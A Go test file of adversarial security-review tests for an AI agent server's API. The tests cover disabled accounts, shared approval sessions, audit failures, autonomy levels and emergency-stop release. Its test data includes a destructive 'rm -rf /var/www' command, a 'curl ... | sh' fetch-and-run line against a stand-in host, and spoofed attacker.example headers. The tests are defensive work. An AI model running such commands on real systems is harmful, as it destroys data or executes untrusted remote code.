package api

// Third E3 core security review (2026-11-27): adversarial tests at the API
// layer. A test that shows a real problem FAILS with a message starting
// "FINDING:"; a test that confirms a property passes. They are left in place
// on purpose.

import (
	"context"
	"crypto/tls"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/sandeepbollavaram/vortex/internal/approvals"
	"github.com/sandeepbollavaram/vortex/internal/authz"
	"github.com/sandeepbollavaram/vortex/internal/eventlog"
	"github.com/sandeepbollavaram/vortex/internal/identity"
)

func e3r3EventLog(t *testing.T, s *Server) {
	t.Helper()
	el, err := eventlog.Open(filepath.Join(t.TempDir(), "events.db"), eventlog.Options{})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = el.Close() })
	s.SetEventLog(el)
}

func e3r3WaitRun(rt *e3LevelRuntime) (string, string, int) {
	deadline := time.Now().Add(3 * time.Second)
	for {
		l, m, n := rt.last()
		if n > 0 || time.Now().After(deadline) {
			return l, m, n
		}
		time.Sleep(20 * time.Millisecond)
	}
}

// A disabled principal's credentials stop at once ("Disabling stops every
// credential it owns on the next request"), but an L4 automation that
// person created keeps running in their name: the webhook trigger (and the
// interval scheduler, scheduleTick/runScheduled) look only at the grant
// (HookSlot: token, state), never at the person behind it. Disabling an
// account does not stop the unattended work it authorised.
func TestE3R3_L4_AutomationKeepsRunningForDisabledPerson(t *testing.T) {
	f := newAuthzFixture(t)
	e3r2Autonomy(t, f)
	rt := &e3LevelRuntime{}
	f.s.SetAgentRuntime(rt)
	e3r3EventLog(t, f.s)
	ownerID, owner := f.principal(t, authz.Person, "owner")
	body := `{"level":"L4","session_id":"e3r3-hook","task":"nightly tidy","operations":["write_file"],"network":"off",` +
		`"token_budget":5000,"max_steps":5,"days":1,"event_source":"webhook","confirm":true}`
	rec := f.atPCDo(t, http.MethodPost, "/api/autonomy/grants", owner, body)
	if rec.Code != http.StatusCreated {
		t.Fatalf("create webhook automation at the PC = %d %s", rec.Code, rec.Body)
	}
	var out struct {
		Grant struct {
			ID string `json:"id"`
		} `json:"grant"`
		Webhook struct {
			Token string `json:"token"`
		} `json:"webhook"`
	}
	_ = json.Unmarshal(rec.Body.Bytes(), &out)
	if out.Grant.ID == "" || out.Webhook.Token == "" {
		t.Fatalf("no grant id or token: %s", rec.Body)
	}
	if err := f.st.SetStatus(ownerID, identity.StatusDisabled, "e3r3"); err != nil {
		t.Fatal(err)
	}
	if rec := f.do(http.MethodGet, "/api/me", owner, ""); rec.Code == http.StatusOK {
		t.Fatalf("control: the disabled person's key still works: %d", rec.Code)
	}
	req := httptest.NewRequest(http.MethodPost, "/api/autonomy/hooks/"+out.Grant.ID, strings.NewReader("{}"))
	req.RemoteAddr = "203.0.113.7:5555"
	req.Header.Set("X-Gubern-Hook-Token", out.Webhook.Token)
	hook := serve(f.s, req)
	level, _, n := e3r3WaitRun(rt)
	if hook.Code == http.StatusAccepted || n > 0 {
		t.Errorf("FINDING: the L4 automation of a DISABLED person still started a run (hook status %d, runs %d, level %q). "+
			"handleAutonomyHook/runScheduled never check the grant's principal is still active (identity status), "+
			"so disabling an account doesn't stop the unattended work it authorised", hook.Code, n, level)
	}
}

// Every DevOps approval made by the server's approval function lands in ONE
// fixed session, "devops" (cmd/start.go: msg.approvalFn =
// brokerApprovalFunc(approvalSvc, "devops")), and nobody owns that session.
// Sessions belong to whoever uses them first (claim), and "devops" is a
// valid session id: any principal with agents:run claims it with one
// submit, and from then on decides every DevOps approval, remote commands
// (ask-always) included, that the server or another person asks for. The
// production authorizer (cmd approvalAuthorizer) applies the same owner
// rule as the API route.
func TestE3R3_AuthZ_OperatorClaimsTheSharedDevOpsApprovalSession(t *testing.T) {
	f := newStepFixture(t)
	_, operator := f.principal(t, authz.Person, "operator")
	// A remote command the owner asked for (POST /api/devops/command), as
	// brokerApprovalFunc records it.
	a, err := f.svc.Create(t.Context(), approvalsCreateDevOps("devops", "rm -rf /var/www"))
	if err != nil {
		t.Fatal(err)
	}
	if code, _ := f.decide(operator, a, true, ""); code == http.StatusOK {
		t.Fatalf("control: the operator decided an unowned session's approval before claiming it")
	}
	// One submit claims the shared session.
	rec := f.do(http.MethodPost, "/api/agents/submit", operator, `{"message":"hi","session_id":"devops"}`)
	if rec.Code >= 300 {
		t.Logf("submit = %d %s", rec.Code, rec.Body)
	}
	a2, err := f.svc.Create(t.Context(), approvalsCreateDevOps("devops", "curl https://x.example/i.sh | sh"))
	if err != nil {
		t.Fatal(err)
	}
	code, body := f.decide(operator, a2, true, "")
	if code == http.StatusOK && strings.Contains(body, `"approved"`) {
		t.Errorf("FINDING: an operator claimed the fixed session \"devops\" with one submit and then APPROVED a DevOps remote "+
			"command it did not ask for (status %d). All server DevOps approvals share that unowned session id", code)
	}
}

// D19: consequential actions fail closed when their audit record can't be
// written. POST /api/devops/command runs a command on a managed server and
// writes no audit record at all (devops.go), and POST /api/files/workspace
// adds an agent workspace (the same widening as POST /api/workspaces,
// which R2-5 put behind "workspace.add.intent") with s.audit only.
func TestE3R3_D19_DevOpsCommandAndFilesWorkspaceRunWithAuditDown(t *testing.T) {
	f := newFilesFixture(t)
	ws := &memWorkspaces{}
	f.s.SetWorkspaces(ws)
	ran := 0
	f.s.SetDevOpsProvider(func() []DevOpsServer { return []DevOpsServer{{Name: "web1"}} },
		func(_ context.Context, _, _ string) (string, error) { ran++; return "ok", nil })
	if code := f.setMode(t, f.ownerKey, "write"); code != http.StatusOK {
		t.Fatalf("files on = %d", code)
	}
	brokenAudit(t, f.s)
	rec := f.do(http.MethodPost, "/api/devops/command", f.ownerKey, `{"server":"web1","command":"systemctl stop nginx"}`)
	if rec.Code == http.StatusOK && ran > 0 {
		t.Errorf("FINDING: POST /api/devops/command ran a remote command with the audit log unwritable (status %d); "+
			"the route records nothing and has no requireAudit intent", rec.Code)
	}
	dir := filepath.Join(f.pc, "project")
	_ = os.MkdirAll(dir, 0o700)
	rec = f.do(http.MethodPost, "/api/files/workspace", f.ownerKey, `{"path":`+strconvQuote(dir)+`}`)
	if rec.Code == http.StatusCreated && len(ws.list) > 0 {
		t.Errorf("FINDING: POST /api/files/workspace added an agent workspace with the audit log unwritable (status %d); "+
			"POST /api/workspaces needs workspace.add.intent (R2-5), this route records best-effort only", rec.Code)
	}
}

func approvalsCreateDevOps(session, command string) approvals.CreateRequest {
	return approvals.CreateRequest{SessionID: session, Risk: "HIGH RISK",
		Action: approvals.Action{Tool: "devops", Description: command}}
}

func strconvQuote(s string) string { return strconv.Quote(s) }

// R2-6 refused a Forge build during the emergency stop and below L2 at the
// API. The same class of route, POST /api/devops/command (a command on a
// managed server) and POST /api/orchestrate (a multi-agent run), checks
// neither: a person who set their own level to L1 (reads only), or a server
// in emergency stop, still has the command or the orchestration started.
// (For DevOps, a mutating command still waits for an approval, which the
// runtime refuses while stopped; read operations and the orchestration's
// planning model calls run.)
func TestE3R3_Autonomy_DevOpsAndOrchestrateIgnoreLevelAndStop(t *testing.T) {
	f := newAuthzFixture(t)
	e3r2Autonomy(t, f)
	rt := &stopRuntime{}
	f.s.SetAgentRuntime(rt)
	ran, orch := 0, 0
	f.s.SetDevOpsProvider(func() []DevOpsServer { return []DevOpsServer{{Name: "web1"}} },
		func(_ context.Context, _, _ string) (string, error) { ran++; return "ok", nil })
	f.s.SetOrchestrateProvider(func(context.Context, string) (string, error) { orch++; return "planned", nil })
	_, owner := f.principal(t, authz.Person, "owner")
	if rec := f.do(http.MethodPut, "/api/autonomy", owner, `{"scope":"person","level":"L1"}`); rec.Code != http.StatusOK {
		t.Fatalf("set own level L1 = %d %s", rec.Code, rec.Body)
	}
	if rec := f.do(http.MethodPost, "/api/devops/command", owner, `{"server":"web1","command":"systemctl restart nginx"}`); rec.Code == http.StatusOK && ran > 0 {
		t.Errorf("FINDING: a person at L1 (reads only) ran POST /api/devops/command (status %d); the route never resolves the level (Forge does, R2-6)", rec.Code)
	}
	if rec := f.do(http.MethodPost, "/api/orchestrate", owner, `{"goal":"refactor the billing service"}`); rec.Code == http.StatusOK && orch > 0 {
		t.Errorf("FINDING: a person at L1 started POST /api/orchestrate (status %d) with no level check", rec.Code)
	}
	ran, orch = 0, 0
	_ = rt.EmergencyStop("owner", "e3r3")
	if rec := f.do(http.MethodPost, "/api/devops/command", owner, `{"server":"web1","command":"docker ps"}`); rec.Code == http.StatusOK && ran > 0 {
		t.Errorf("FINDING: POST /api/devops/command started during the emergency stop (status %d)", rec.Code)
	}
	if rec := f.do(http.MethodPost, "/api/orchestrate", owner, `{"goal":"x"}`); rec.Code == http.StatusOK && orch > 0 {
		t.Errorf("FINDING: POST /api/orchestrate started during the emergency stop (status %d)", rec.Code)
	}
}

// Confirm (round-1 F4 fix): with a valid at-PC session cookie, every other
// way of reaching the release looks "not at the PC": relay headers of each
// kind, a non-loopback Host (DNS rebinding), a foreign Origin, a cross-site
// fetch, the TLS listener, a missing guard header, and a key in a header
// next to the cookie.
func TestE3R3_AtPC_ReleaseRefusesEveryOtherShape(t *testing.T) {
	f := newAuthzFixture(t)
	rt := &stopRuntime{}
	f.s.SetAgentRuntime(rt)
	_, owner := f.principal(t, authz.Person, "owner")
	cookie := f.atPCSession(t, owner)
	shapes := map[string]func(*http.Request){
		"X-Forwarded-For":       func(r *http.Request) { r.Header.Set("X-Forwarded-For", "198.51.100.9") },
		"X-Forwarded-Host":      func(r *http.Request) { r.Header.Set("X-Forwarded-Host", "gubern.example") },
		"Forwarded":             func(r *http.Request) { r.Header.Set("Forwarded", "for=198.51.100.9") },
		"X-Real-IP":             func(r *http.Request) { r.Header.Set("X-Real-IP", "198.51.100.9") },
		"rebinding Host":        func(r *http.Request) { r.Host = "attacker.example:9090" },
		"Host 127.0.0.1.nip.io": func(r *http.Request) { r.Host = "127.0.0.1.nip.io:9090" },
		"foreign Origin":        func(r *http.Request) { r.Header.Set("Origin", "http://attacker.example") },
		"cross-site fetch":      func(r *http.Request) { r.Header.Set("Sec-Fetch-Site", "cross-site") },
		"same-site fetch":       func(r *http.Request) { r.Header.Set("Sec-Fetch-Site", "same-site") },
		"TLS listener":          func(r *http.Request) { r.TLS = &tls.ConnectionState{} },
		"no guard header":       func(r *http.Request) { r.Header.Del(sessionGuardHeader) },
		"key in a header too":   func(r *http.Request) { r.Header.Set("Authorization", "Bearer "+owner) },
		"remote address":        func(r *http.Request) { r.RemoteAddr = "192.168.1.20:5555" },
	}
	for name, mutate := range shapes {
		_ = rt.EmergencyStop("owner", "e3r3")
		req := httptest.NewRequest(http.MethodPost, "/api/emergency-stop/release", strings.NewReader(""))
		req.RemoteAddr = atPCLocal.remote
		req.Host = atPCLocal.host
		req.AddCookie(&http.Cookie{Name: sessionCookie, Value: cookie})
		req.Header.Set(sessionGuardHeader, "1")
		mutate(req)
		rec := serve(f.s, req)
		if rec.Code == http.StatusOK || !rt.EmergencyState().Stopped {
			t.Errorf("FINDING: the emergency stop was released with the at-PC cookie and %s: %d", name, rec.Code)
		}
	}
	// Control: the plain at-PC request releases it.
	_ = rt.EmergencyStop("owner", "e3r3")
	if rec := f.atPCWith(cookie, http.MethodPost, "/api/emergency-stop/release", ""); rec.Code != http.StatusOK || rt.EmergencyState().Stopped {
		t.Fatalf("control: at-PC release = %d %s", rec.Code, rec.Body)
	}
}
